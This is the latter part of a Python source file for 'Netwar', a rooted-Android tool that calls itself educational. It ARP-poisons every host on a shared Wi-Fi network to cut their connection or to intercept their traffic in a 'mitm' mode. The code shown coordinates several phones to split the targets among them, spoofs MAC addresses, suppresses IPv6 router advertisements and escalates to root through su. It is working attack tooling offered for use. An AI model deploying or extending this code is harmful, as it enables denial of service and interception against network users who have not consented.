        self.poisoner.start()
        try:
            old.sock.close()
        except Exception:
            pass

    def ui_active(self):
        return bool(self.ui) and self.ui.tty and not self.cfg.get("no_ui")

    def render(self):
        if self.ui_active():
            try:
                self.ui.render(self)
                return
            except Exception as e:
                log.quiet = False
                self.ui = None
                log("ui disabled (%s) - falling back to log lines" % e)
        if time.time() - self._last_log < self.cfg.get("status_interval", 30.0):
            return
        self._last_log = time.time()
        idx, n = self.shard_params()
        log("STATE=%s  %d target(s), %d remote, shard %d/%d, peers %d, cycles %d, fwd %s, up %s"
            % (self.state.upper(), len(self.targets), len(self.remote), idx, n,
               self.coord.npeers() if self.coord else 0,
               self.poisoner.cycles if self.poisoner else 0,
               self.forward.read(), human_dur(time.time() - self.started)))

    # -- commands ----------------------------------------------------------
    def submit_command(self, line):
        """Run one command typed into the live view, and show the reply."""
        try:
            reply = self.handle_command(line)
        except Exception as e:
            reply = "ERR %s" % e
        first = (reply or "").splitlines()[0] if reply else ""
        self.cmd_reply = ("%s  ->  %s" % (line, first))[:120]
        self.cmd_reply_at = time.time()
        log("cmd %r -> %s" % (line, first))
        return first

    def handle_command(self, line):
        p = line.split()
        if not p:
            return "ERR empty"
        c = p[0].lower()
        if c in ("help", "?"):
            return ("commands: status | pause | resume | rescan | cut IP | "
                    "restore IP | protect IP | start | stop | quit")
        if c == "status":
            return self.status_text()
        if c == "json":
            # machine-readable snapshot for the dashboard: state, split and
            # the live lobby membership
            peers = self.coord.alive() if self.coord else {}
            idx, n = self.shard_params()
            with self.lock:
                mine = len(self.targets)
                rem = len(self.remote)
            devs = [{"role": device_kind(getattr(self, "can_cut", True)),
                     "ip": self.info.ip, "state": self.state.upper(),
                     "me": True, "targets": mine, "ver": VERSION}]
            for pid, p in sorted(peers.items(),
                                 key=lambda kv: ipkey(kv[1].get("ip") or "")):
                devs.append({"role": peer_kind(p),
                             "ip": p.get("ip") or "?",
                             "state": str(p.get("state", "?")).upper(),
                             "me": False,
                             "targets": int(p.get("n") or 0),
                             "ver": p.get("ver") or "-"})
            return json.dumps({
                "state": self.state.upper(), "shard": [idx, n],
                "ssid": getattr(self.info, "ssid", "") or "",
                "devices": devs, "peers": len(peers),
                "targets": {"all": mine + rem, "mine": mine,
                            "other": rem},
                "fwd": self.forward.read()})
        if c in ("dashboard", "dash"):
            action = p[1].lower() if len(p) > 1 else "on"
            if action not in ("on", "off", "status"):
                return "ERR dashboard on|off|status"
            url, why = esp_dashboard(action)
            if url:
                return "OK dashboard %s %s" % (action, url)
            if action == "status" and "stopped" in why:
                return "OK dashboard off"
            return "ERR %s" % why
        if c == "pause":
            self.poisoner and setattr(self.poisoner, "paused", True)
            return "OK paused"
        if c == "resume":
            self.poisoner and setattr(self.poisoner, "paused", False)
            return "OK resumed"
        if c == "rescan":
            self.reconcile()
            return "OK rescan targets=%d" % len(self.targets)
        if c == "cut" and len(p) > 1:
            mac = resolve_mac(self.info.iface, self.info.mac, self.info.ip, p[1])
            if not mac:
                return "ERR no mac for %s" % p[1]
            self.protected.pop(p[1], None)
            self._seen_at[p[1]] = time.time()
            with self.lock:
                self.targets[p[1]] = mac
                self.state_since[p[1]] = ("cut", time.time())
            return "OK cut %s %s" % (p[1], mac)
        if c == "restore" and len(p) > 1:
            with self.lock:
                mac = self.targets.pop(p[1], None)
            if mac and self.poisoner:
                self.poisoner.restore(p[1], mac, rounds=6)
            return "OK restored %s" % p[1] if mac else "ERR not a target"
        if c == "protect" and len(p) > 1:
            self.protected[p[1]] = "user"
            with self.lock:
                mac = self.targets.pop(p[1], None)
            if mac and self.poisoner:
                self.poisoner.restore(p[1], mac, rounds=6)
            return "OK protected %s" % p[1]
        if c in ("start", "start-all") and not getattr(self, "can_cut", True):
            return "ERR sensor mode - this device only scans and reports"
        if c == "start":
            ok = self.go_attack()
            idx, n = self.shard_params()
            return ("OK STATE=ATTACK shard=%d/%d targets=%d" % (idx, n, len(self.targets))
                    if ok else "ERR cannot resolve the gateway yet")
        if c == "start-all":
            ok = self.go_attack()
            if self.coord:
                self.coord.send_cmd("start")
            idx, n = self.shard_params()
            return ("OK start-all sent, shard=%d/%d targets=%d"
                    % (idx, n, len(self.targets)) if ok else "ERR gateway unresolved")
        if c == "stop":
            n = self.do_stop()
            if self.coord:
                self.coord.send_cmd("stop")
            return "OK STATE=READY restored=%d" % n
        if c == "restore-all":
            n = self.do_stop()
            self.stop_evt.set()
            return "OK restored %d host(s), stopping" % n
        if c == "quit":
            self.stop_evt.set()
            return "OK bye"
        return "ERR unknown command"

    # -- lifecycle ---------------------------------------------------------
    def shutdown(self):
        if getattr(self, "_down", False):
            return
        self._down = True
        self.stop_evt.set()
        with self.lock:
            snap = list(self.targets.items())
        if snap:
            log("restoring %d host(s)" % len(snap))
        if snap and self.poisoner:
            try:
                self.poisoner.restore_many(snap, rounds=6)
            except Exception:
                pass
        if self.poisoner:
            self.poisoner.stop()
        if self.ra:
            self.ra.stop()
        if self.keys:
            self.keys.stop()
        if self.input:
            self.input.stop()
        if self.updater:
            self.updater.stop()
        if self.hostsrv:
            self.hostsrv.stop()
        if self.control:
            self.control.stop()
        if self.coord:
            self.coord.stop()
        self.fw.down()
        self.forward.restore()
        self.quiet.down()
        self.bg.restore()
        if self.spoof.restore():
            log("identity: interface MAC restored to %s" % self.spoof.real_mac)
        try:
            if os.path.exists(PID_PATH):
                os.unlink(PID_PATH)
        except Exception:
            pass
        wakelock(False)
        log("restored. ip_forward=%s" % self.forward.read())

    def go_attack(self, epoch=None):
        """Leave the lobby and start cutting whatever this shard owns.

        `epoch` is set when this start was adopted from a peer heartbeat, so
        the session keeps the token it began with and no new token is
        invented on every adoption.
        """
        if not getattr(self, "can_cut", True):
            log("sensor mode: scan/report only - not cutting")
            return False
        if self.state == "attack":
            return True
        for _ in range(3):
            self.info.gw_mac = resolve_mac(self.info.iface, self.info.mac,
                                          self.info.ip, self.info.gw_ip)
            if self.info.gw_mac:
                break
            time.sleep(1.0)
        if not self.info.gw_mac:
            # the heartbeat-driven START retries, so this is not fatal
            log("cannot resolve gateway MAC %s - staying READY, will retry"
                % self.info.gw_ip)
            return False
        self.reconcile()          # apply the agreed shard before cutting
        if self.mode == "cut":
            self.forward.block()
        else:
            self.forward.allow()
            self.fw.up()
        if self.cfg.get("ra", True) and self.ra is None:
            self.ra = RAsuppress(self.info, self.targets, self.lock,
                                 period=10.0)
            self.ra.start()
        if self.poisoner is None:
            self.poisoner = Poisoner(self.info, self.targets, self.lock,
                                     interval=self.cfg.get("interval", 0.3),
                                     jitter=self.cfg.get("jitter", 0.1),
                                     pair_mode=self.cfg.get("pair_mode", "gateway"),
                                     on_host=self._on_arp_host)
            self.poisoner.start()
        self.poisoner.paused = False
        self.state = "attack"
        self.start_epoch = epoch or ("%x%s"
                                     % (int(time.time()), os.urandom(3).hex()))
        if self.coord:
            self.coord.start_epoch = self.start_epoch
            self.coord.note_epoch(self.start_epoch)
            self.coord.suppress_start_until = 0.0
            self.coord._seen_epoch = self.start_epoch
            self.coord.state = "attack"
        idx, n = self.shard_params()
        log("STATE=ATTACK  shard %d/%d  %d target(s)"
            % (idx, n, len(self.targets)))
        return True

    def do_stop(self):
        """Restore every host and drop back into the lobby."""
        ep = self.start_epoch
        with self.lock:
            snap = list(self.targets.items())
        already_ready = self.state == "ready"
        # The local teardown runs even when this device never left the lobby.
        # A laptop that only forwards for the shard (0 targets of its own) sits
        # in state "ready" the whole attack, so the early return that used to
        # sit here stopped every phone and left the local machine's forward/
        # NAT stage up - the dashboard said DISABLED while the laptop still
        # carried the cut. Both teardown calls are idempotent, so the repeated
        # STOP that START/STOP broadcasts produce still costs nothing.
        if snap and self.poisoner:
            self.poisoner.restore_many(snap, rounds=6)
        if self.poisoner:
            self.poisoner.paused = True
        self.forward.restore()
        self.fw.down()
        if self.ra:
            self.ra.stop()
            self.ra = None
        if already_ready and not snap:
            return 0
        self.state = "ready"
        self.start_epoch = ""
        if self.coord:
            if ep:
                self.coord.note_stopped(ep)
            self.coord.start_epoch = ""
            # remember the token we just saw, so the peer still attacking does
            # not re-adopt us the moment we go back to READY
            self.coord.note_epoch(getattr(self.coord, "last_epoch_seen", ""))
            self.coord._seen_epoch = getattr(self.coord, "last_epoch_seen", "")
            # A phone that missed the STOP keeps advertising the token it was
            # started with, and adopting it is exactly "the attack starts
            # again a moment after STOP". Refuse heartbeat-adopted starts
            # for a while; an explicit START broadcast always works.
            self.coord.suppress_start_until = time.time() + 120.0
            self.coord.state = "ready"
        log("STATE=READY - %d host(s) restored" % len(snap))
        return len(snap)

    def print_plan(self):
        peers = self.coord.alive() if self.coord else {}
        idx, n = self.shard_params()
        if not getattr(self, "can_cut", True):
            cutters = (len(self.coord.agent_ids(cutters=True))
                       if self.coord else 0)
            log("sensor: %d host(s) visible, %d cutter(s) in the lobby"
                % (len(self.targets) + len(self.remote), cutters))
            return
        ips = [self.info.ip] + [p.get("ip", "?") for p in peers.values()]
        log("lobby: %d device(s) - %s" % (n, ", ".join(sorted(ips))))
        log("plan : this phone takes %d of %d target(s)  (shard %d/%d)"
            % (len(self.targets), len(self.targets) + len(self.remote), idx, n))

    def _wait_network(self):
        """A MAC change drops the association; wait for a lease again."""
        for _ in range(20):
            if self.stop_evt.is_set():
                return False
            if self.info.carrier_up():
                try:
                    self.info.refresh()
                    return True
                except Exception:
                    pass
            self.stop_evt.wait(1.0)
        return False

    def _refresh_identity(self):
        """Follow a Wi-Fi re-association.

        Android re-randomizes the MAC and hands out a new DHCP lease, so the
        daemon must adopt the new address instead of advertising - and
        forging ARP from - one that no longer exists.
        """
        old_ip, old_mac = self.info.ip, self.info.mac
        if not self.info.refresh():
            return False
        self.fw.iface = self.info.iface
        log("network changed: %s/%s -> %s/%s"
            % (old_ip, old_mac, self.info.ip, self.info.mac))
        self.protected.pop(old_ip, None)
        self.protected[self.info.ip] = "self"
        try:
            self.info.gw_ip = self.info._gateway(self.info.iface)
        except Exception:
            pass
        self.protected[self.info.gw_ip] = "gateway"
        if self.info.mac != old_mac and not self.cfg.get("name"):
            old_id = self.agent_id
            self.spoof.identity = random_mac()
            self.agent_id = self.spoof.identity
            if self.coord:
                self.coord.caps.pop(old_id, None)
                self.coord.agent_id = self.agent_id
                self.coord.caps[self.agent_id] = (
                    "cut" if self.can_cut else "scan")
        if self.coord:
            self.coord.bcast = [self.info.bcast, "255.255.255.255"]
            with self.coord.lock:
                self.coord.peers.clear()
                self.coord.dup_ids.clear()
                self.coord.known.clear()
        self._last_ids = []
        self.last_scan = 0.0
        return True

    def _on_arp_host(self, ip, mac):
        """A host we do not know is talking - rescan now, do not wait."""
        if not ip or ip in self.protected or mac in (ZERO_MAC, self.info.mac):
            return
        if ip in self.targets or ip in self.remote:
            return
        try:
            if ipaddress.ip_address(ip) not in self.info.net:
                return
        except ValueError:
            return
        now = time.time()
        if now - getattr(self, "_new_host_at", 0.0) < 5.0:
            return
        self._new_host_at = now
        if ip not in getattr(self, "_new_host_log", ()):
            self._new_host_log = getattr(self, "_new_host_log", set())
            self._new_host_log.add(ip)
            log("new host %s - rescanning now" % ip)
        self.last_scan = 0.0

    def _on_cmd(self, cmd, from_id, from_ip, epoch=None):
        if cmd == "start":
            log("START received from %s" % (from_ip or from_id))
            self.go_attack(epoch)
        elif cmd == "stop":
            if self.state == "attack":
                log("STOP received from %s" % (from_ip or from_id))
            self.do_stop()

    def _on_peer(self, msg):
        """A lobby peer must never become a target.

        The board is the page's own host. If its heartbeat is missed for a
        moment the 12 s liveness table forgets it, and a cutting phone could
        then poison the very device serving the dashboard - which makes STOP
        unreachable. Remember every peer by IP and MAC the moment it is heard;
        the persistent registry also covers a daemon restart.
        """
        ip = msg.get("ip")
        mac = (msg.get("mac") or "").lower()
        if not ip:
            return
        self.protected[ip] = "agent"
        if mac and self.registry:
            self.registry.remember(ip=ip, mac=mac)

    def _on_stop_epoch(self, ep, from_id, from_ip):
        """A heartbeat says session `ep` is over - obey it.

        STOP used to be a lone broadcast. A phone with its screen off or in
        Wi-Fi power save could miss it and keep cutting long after every
        other phone (and the dashboard) said DISABLED.
        """
        if self.state != "attack" or ep != self.start_epoch:
            return
        log("STOP received from %s (heartbeat)" % (from_ip or from_id))
        self.do_stop()

    def _on_signal(self, *_):
        self.stop_evt.set()

    def run(self):
        # single instance
        if os.path.exists(PID_PATH):
            try:
                with open(PID_PATH) as f:
                    old = int(f.read().strip())
                # a recycled PID must not block us: check it is really Netwar
                alive = False
                try:
                    with open("/proc/%d/cmdline" % old, "rb") as cf:
                        alive = "netwar" in cf.read().decode("utf-8", "replace")
                except Exception:
                    alive = False
                if old == os.getpid():
                    alive = False     # pid file left by the exec'd updater
                if alive:
                    log("FATAL: another Netwar is running (pid %d)" % old)
                    return 4
                log("clearing stale pid file (pid %d is not Netwar)" % old)
            except (ValueError, OSError):
                pass
        with open(PID_PATH, "w") as f:
            f.write(str(os.getpid()))

        # A fresh random identity per run; the interface MAC is only touched
        # when the driver allows it and is always written back on quit.
        if self.spoof.apply(self.cfg.get("spoof_hw")):
            log("identity: interface MAC %s -> %s (restored on quit)"
                % (self.spoof.real_mac, self.spoof.identity))
            self._wait_network()
        else:
            log("identity: random Netwar id %s (wire MAC %s untouched)"
                % (self.spoof.identity, self.info.mac))
        # Android only: silence every app that is not Netwar while we run.
        if self.quiet.apply():
            log("quiet mode: background traffic suppressed (restored on quit)")
        killed = self.bg.sweep(force=True)
        if killed:
            log("background: killed cached processes of %d app(s) "
                "(Android restarts them on demand)" % killed)

        self.control = Control(self)
        self.control.start()

        if not self.solo:
            self.coord = Coordinator(self.info, self.agent_id,
                                     [self.info.bcast, "255.255.255.255"])
            self.coord.state = self.state
            self.coord.can_cut = self.can_cut
            self.coord.kind = device_kind(self.can_cut)
            # know our own capability before any heartbeat arrives: a sensor
            # must not count itself as a cutter (it would own a shard)
            self.coord.caps[self.agent_id] = (
                "cut" if self.can_cut else "scan")
            self.coord.on_cmd = self._on_cmd
            self.coord.on_stop_epoch = self._on_stop_epoch
            self.coord.on_peer = self._on_peer
            self.coord.start()
        self.updater = UpdateServer()
        self.updater.start()
        self.hostsrv = HostServer(self)
        self.hostsrv.start()
        if not self.cfg.get("no_keys") and self.can_cut and is_android():
            self.keys = VolumeKeys(self)
            self.keys.start()

        if not wakelock(True) and is_android():
            log("warning: no wakelock - the attack may pause once the "
                "screen is off")
        else:
            log("wakelock held - the screen may turn off, the attack does not")
        role = "sensor" if not self.can_cut else self.mode
        log("%s %s  iface=%s  me=%s/%s  gw=%s  mode=%s  shard=%s"
            % (NAME, VERSION, self.info.iface, self.info.ip, self.info.mac,
               self.info.gw_ip, role,
               ("%s/%s" % (self.manual_index, self.agents))
               if self.manual_index is not None else "auto"))

        atexit.register(self.shutdown)
        for sig in (signal.SIGINT, signal.SIGTERM, signal.SIGHUP):
            try:
                signal.signal(sig, self._on_signal)
            except Exception:
                pass

        if self.ui_active():
            log.quiet = True        # the UI owns stdout from here on
            self.input = InputLine(self)
            self.input.start()
            # Draw the lobby frame before the blocking join/auto-update work.
            # reconcile() + auto_update() took 13.8 s on a laptop with the
            # screen empty, which reads as "the app did not open"; the main
            # loop repaints this frame as soon as the work returns.
            self.render()

        self.reconcile()
        if self.state == "ready":
            # before entering the lobby, take a newer engine from a peer and
            # restart straight into the lobby - no user action needed
            self.auto_update()
        if self.state == "ready" and self.can_cut and \
                self.forward.read() == "0":
            # A daemon killed mid-cut (or a phone that never restored) leaves
            # forwarding off, and that stale 0 would become the value a later
            # cut restores to. The lobby always starts from forwarding on.
            log("forwarding was off (left by an interrupted cut) - enabling")
            self.forward.write(1)
        if not self.can_cut:
            self.state = "ready"
        if self.state == "attack":
            # cfg starts at "attack" when --ready is absent, but go_attack()
            # no-ops on that state - so a direct start never locked forwarding,
            # installed the mitm rules or created the poisoner. Drop to READY
            # first so the bring-up actually runs.
            self.state = "ready"
            self.go_attack()
        else:
            log("STATE=READY - in the lobby, nothing is cut yet")
            self.print_plan()

        last_status = time.time()

        while not self.stop_evt.is_set():
            if self.state == "attack" and not self.info.carrier_up():
                log("wifi dropped - waiting for carrier")
                while not self.info.carrier_up() and not self.stop_evt.is_set():
                    self.stop_evt.wait(2.0)
                if self.stop_evt.is_set():
                    break
                log("wifi back - re-resolving gateway")
                try:
                    self.info.gw_ip = self.info._gateway(self.info.iface)
                    self.info.gw_mac = resolve_mac(self.info.iface, self.info.mac,
                                                   self.info.ip, self.info.gw_ip)
                    self.last_scan = 0
                except Exception as e:
                    log("re-resolve failed: %s" % e)
                continue

            if time.time() - getattr(self, "_id_check_at", 0.0) >= 5.0:
                self._id_check_at = time.time()
                try:
                    self._refresh_identity()
                except Exception as e:
                    log("identity refresh failed: %s" % e)
            ids = self.coord.agent_ids() if self.coord else []
            if ids != self._last_ids:
                # a phone joined or left the lobby: re-split immediately
                self._last_ids = ids
                self.last_scan = 0.0
                if len(ids) > 1:
                    idx, n = self.shard_params()
                    log("devices: %d in the split - this one is shard %d/%d"
                        % (n, idx, n))
            if time.time() - self.last_scan >= self.cfg.get("rescan", 60.0):
                try:
                    self.reconcile()
                except Exception as e:
                    # never let one bad sweep freeze the split until next boot
                    log("rescan failed: %s" % e)
                    self.last_scan = time.time()
            try:
                self.enforce_shard()
            except Exception as e:
                log("re-split failed: %s" % e)
            self.guard_peers()
            self.watch_poisoner()
            if self.state == "ready":
                # A phone carrying a newer engine is often tapped READY after
                # this one, so the startup check alone left it behind. Keep
                # looking while nothing is cut; the re-exec is safe here.
                self.auto_update(wait=0.0)
            self.bg.sweep()
            self.render()
            self.stop_evt.wait(1.0)

        self.shutdown()
        if log.quiet:
            # the UI owns stdout, so its last frame is still on screen: put a
            # plain line under it instead of leaving a frozen ATTACK frame
            log.quiet = False
            log("stopped - nothing is being cut (ip_forward=%s)"
                % self.forward.read())
        return 0


# ---------------------------------------------------------------------------
# config + CLI
# ---------------------------------------------------------------------------

CONF_NAME = ".netcut.conf"


def conf_paths():
    home = os.environ.get("HOME") or "/data/data/com.termux/files/home"
    return [os.path.join(home, CONF_NAME), os.path.join(RUNDIR, "netcut.conf")]


def load_conf():
    cfg = {}
    for path in conf_paths():
        try:
            with open(path) as f:
                for line in f:
                    line = line.strip()
                    if not line or line.startswith("#") or "=" not in line:
                        continue
                    k, v = line.split("=", 1)
                    cfg[k.strip().lower()] = v.strip().strip('"').strip("'")
        except Exception:
            continue
    return cfg


def settings(args):
    """Config file first, then command line."""
    cfg = load_conf()

    def pick(key, default=None):
        val = getattr(args, key, None)
        if val is not None:
            return val
        if key in cfg:
            return cfg[key]
        return default

    out = {
        "iface": pick("iface"),
        "control_iface": pick("control_iface"),
        "mode": pick("mode", "cut"),
        "rescan": float(pick("rescan", 20.0)),
        "interval": float(pick("interval", 0.3)),
        "jitter": float(pick("jitter", 0.1)),
        "scan_timeout": float(pick("scan_timeout", 1.5)),
        "probe_timeout": float(pick("probe_timeout", 0.6)),
        "status_interval": float(pick("status_interval", 30.0)),
        "pair_mode": pick("pair_mode", "gateway"),
        "name": pick("name"),
        "only": pick("only"),
        "except": pick("except_", cfg.get("except")),
        "protect": pick("protect"),
        "solo": pick("solo", False),
        "no_agent_guard": pick("no_agent_guard", False),
        "ra": pick("ra", True),
        "agents": pick("agents", 1),
        "index": pick("index"),
        "no_ui": pick("no_ui", False),
        "no_update": pick("no_update", False),
        "no_keys": pick("no_keys", False),
        "no_spoof": pick("no_spoof", False),
        "spoof_hw": pick("spoof_hw", False),
        "no_quiet": pick("no_quiet", False),
        "no_bgkill": pick("no_bgkill", False),
        "sensor": pick("sensor", False),
    }
    for k in ("solo", "no_agent_guard", "ra", "no_ui", "no_update",
              "no_keys", "no_spoof", "spoof_hw", "no_quiet", "no_bgkill",
              "sensor"):
        if isinstance(out[k], str):
            out[k] = out[k].lower() not in ("0", "false", "no", "off")
    for k in ("only", "except", "protect"):
        if isinstance(out[k], str):
            out[k] = out[k].split()
    if isinstance(out["index"], str):
        out["index"] = None if out["index"].lower() == "auto" else int(out["index"])
    out["state"] = "ready" if getattr(args, "ready", False) else "attack"
    return out


def build_parser():
    p = argparse.ArgumentParser(
        prog="netwar",
        description="Netwar - educational wireless security testing tool "
                    "for rooted Android / Termux.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""examples:
  netwar                             cut everything this phone owns
  netwar --only 192.168.1.108        cut one host
  netwar --index 0 --agents 2        fixed shard (info.txt style)
  netwar --mode mitm                 forward while poisoning
  netwar --status | --restore        inspect / undo
""")
    p.add_argument("--iface")
    p.add_argument("--control-iface", metavar="IFACE",
                   help="link that reaches the peers; never cut, never bound "
                        "for frames")
    p.add_argument("--only", nargs="+", metavar="IP|CIDR")
    p.add_argument("--except", dest="except_", nargs="+", metavar="IP|CIDR")
    p.add_argument("--protect", nargs="+", metavar="IP|CIDR")
    p.add_argument("--index", help="0..agents-1, or 'auto' (default)")
    p.add_argument("--agents", type=int, help="number of shards for --index")
    p.add_argument("--name", help="agent id (default: this phone's MAC)")
    p.add_argument("--solo", action="store_true", help="no sharding at all")
    p.add_argument("--mode", choices=("cut", "mitm"))
    p.add_argument("--pair-mode", choices=("gateway", "full"))
    p.add_argument("--no-agent-guard", action="store_true",
                   help="do not spare other Netwar phones (you will cut them)")
    p.add_argument("--no-ra", dest="ra", action="store_false",
                   help="do not suppress IPv6 router advertisements")
    p.add_argument("--interval", type=float)
    p.add_argument("--jitter", type=float)
    p.add_argument("--rescan", type=float)
    p.add_argument("--status-interval", type=float)
    p.add_argument("--scan-timeout", type=float)
    p.add_argument("--probe-timeout", type=float)
    p.add_argument("--log-file", default=DEF_LOG)
    p.add_argument("--no-ui", action="store_true",
                   help="plain log lines instead of the live full-screen view")
    p.add_argument("--no-update", dest="no_update", action="store_true",
                   help="do not adopt a newer engine from a peer phone")
    p.add_argument("--no-keys", dest="no_keys", action="store_true",
                   help="do not grab the volume keys for START/STOP")
    p.add_argument("--no-spoof", dest="no_spoof", action="store_true",
                   help="keep the real MAC as this device's lobby identity")
    p.add_argument("--spoof-hw", dest="spoof_hw", action="store_true",
                   help="also change the interface MAC (restored on quit; "
                        "many Android drivers refuse)")
    p.add_argument("--no-quiet", dest="no_quiet", action="store_true",
                   help="do not silence other apps' traffic while running")
    p.add_argument("--no-bgkill", dest="no_bgkill", action="store_true",
                   help="do not kill cached background app processes")
    p.add_argument("--sensor", action="store_true",
                   help="scan and report only; never cut (works without root)")
    p.add_argument("--attach", action="store_true",
                   help="send commands typed here to a running Netwar")
    p.add_argument("--esp-dashboard", nargs="?", const="on",
                   metavar="ON|OFF|STATUS",
                   help="host the dashboard on the T-Embed and print its URL")
    p.add_argument("--no-elevate", action="store_true")
    p.add_argument("--selftest", action="store_true")
    p.add_argument("--ready", action="store_true",
                   help="join the lobby and wait; nothing is cut until START")
    p.add_argument("--start", action="store_true", help="start a ready daemon")
    p.add_argument("--start-all", dest="start_all", action="store_true",
                   help="start this phone AND every ready phone at once")
    p.add_argument("--stop", action="store_true",
                   help="restore everything and go back to READY")
    p.add_argument("--status", action="store_true")
    p.add_argument("--restore", action="store_true")
    p.add_argument("--pause", action="store_true")
    p.add_argument("--resume", action="store_true")
    p.add_argument("--version", action="version", version=NAME + " " + VERSION)
    return p


def selftest(cfg):
    try:
        info = NetInfo(cfg.get("iface"))
    except Exception as e:
        print("FAIL: %s" % e)
        return 1
    print("interface : %s" % info.iface)
    print("address   : %s/%d" % (info.ip, info.plen))
    print("mac       : %s" % info.mac)
    print("gateway   : %s" % info.gw_ip)
    root = is_root()
    # raw ARP needs CAP_NET_RAW: degrade instead of dying in a traceback when
    # someone runs the self-test as the normal Termux user
    gw_mac = resolve_mac(info.iface, info.mac, info.ip, info.gw_ip) if root else None
    print("gw mac    : %s" % (gw_mac or "UNRESOLVED"))
    print("link-local: %s" % info.link_local())
    print("ip_forward: %s" % ForwardCtl().read())
    print("carrier   : %s" % info.carrier_up())
    print("index     : %s" % cfg.get("index"))
    if not root:
        print("scanning  : skipped (needs root)")
    hosts = arp_scan(info.iface, info.ip, info.mac, info.net, timeout=2.0) if root else {}
    for ip in sorted(hosts, key=ipkey):
        print("  host    : %-15s %s" % (ip, hosts[ip]))
    print("found     : %d host(s)" % len(hosts))
    if not hosts and root:
        print("WARN: nobody answered ARP - AP/client isolation?")
    ok = bool(gw_mac) and len(hosts) > 0
    print("RESULT    : %s" % ("OK" if ok else "INCOMPLETE"))
    return 0 if ok else 1


def elevate(argv):
    py = sys.executable or "python3"
    script = os.path.abspath(__file__)
    inner = "cd %s && exec %s %s %s" % (
        shlex.quote(os.path.dirname(script)), shlex.quote(py),
        shlex.quote(script), " ".join(shlex.quote(a) for a in argv))
    for name in ("su", "/system/bin/su", "/debug_ramdisk/su",
                 "/product/bin/su", "/sbin/su", "tsu", "sudo"):
        exe = shutil.which(name) if not name.startswith("/") else (
            name if os.path.exists(name) else None)
        if not exe:
            continue
        try:
            if name.endswith("sudo"):
                return subprocess.call([exe, "-E", "sh", "-c", inner])
            return subprocess.call([exe, "-c", inner])
        except Exception as e:
            log("elevation via %s failed: %s" % (name, e))
    log("need root: no su found. Install Magisk, or 'pkg install root-repo tsu'.")
    return 1


def have_elevation():
    for name in ("su", "/system/bin/su", "/debug_ramdisk/su",
                 "/product/bin/su", "/sbin/su", "tsu", "sudo"):
        if name.startswith("/"):
            if os.path.exists(name):
                return True
        elif shutil.which(name):
            return True
    return False


def main(argv):
    if argv and argv[0] == "ctl":
        if not is_root():
            return elevate(argv)        # the control socket is root-only
        return ctl_client(" ".join(argv[1:]) or "status")

    args = build_parser().parse_args(argv)
    log.path = args.log_file

    sensor = bool(getattr(args, "sensor", False))
    if not is_root() and not sensor and \
            (args.no_elevate or not have_elevation()):
        sensor = True
        args.sensor = True
        log("no root available - running as a sensor (scan and report only)")

    # talking to a running daemon needs the same privileges it has
    if not is_root() and not sensor and (args.status or args.pause or
                                         args.resume or args.restore or
                                         args.start or args.start_all or
                                         args.stop) and not args.no_elevate:
        return elevate(argv)

    if args.attach and not (args.ready or args.start_all):
        return attach_loop()
    if args.status:
        return ctl_client("status")
    if args.pause:
        return ctl_client("pause")
    if args.resume:
        return ctl_client("resume")
    if args.restore:
        return ctl_client("restore-all")
    if args.start:
        return ctl_client("start")
    if args.start_all:
        rc = ctl_client("start-all")
        if rc == 0 and args.attach:
            # keep this window as a live control prompt for the attack
            return attach_loop()
        return rc
    if args.stop:
        return ctl_client("stop")
    if args.ready and os.path.exists(SOCK_PATH):
        if Control._answering(SOCK_PATH):
            # Already in the lobby: show the plan, then stay attached so a
            # second READY tap does not open a window that ignores typing.
            ctl_client("status")
            return attach_loop()
        try:
            os.unlink(SOCK_PATH)         # stale file after a crash or update
        except OSError:
            pass

    cfg = settings(args)
    ctl = cfg.get("control_iface")
    if ctl and cfg.get("iface") and ctl == cfg.get("iface"):
        # Before any socket: cutting and controlling on one link is the
        # mistake this option exists to make impossible.
        print("control_iface and iface are the same - refusing to run")
        return 2

    if not is_root() and not sensor:
        if args.selftest or args.no_elevate:
            print("WARN: not root - raw ARP needs root")
        else:
            return elevate(argv)

    if args.esp_dashboard is not None:
        url, why = esp_dashboard(str(args.esp_dashboard).lower())
        if url:
            print(url)
            return 0
        sys.stderr.write("dashboard: %s\n" % why)
        return 1

    if args.selftest:
        return selftest(cfg)

    if is_root():
        # Only a daemon may touch these: a --status/--attach client must never
        # remove the running daemon's quiet rules or reset its MAC.
        restore_leftover_mac()
        restore_leftover_quiet()

    try:
        d = Daemon(cfg)
    except Exception as e:
        print("FATAL: %s" % e)
        return 3
    return d.run()


if __name__ == "__main__":
    try:
        sys.exit(main(sys.argv[1:]))
    except KeyboardInterrupt:
        sys.exit(130)
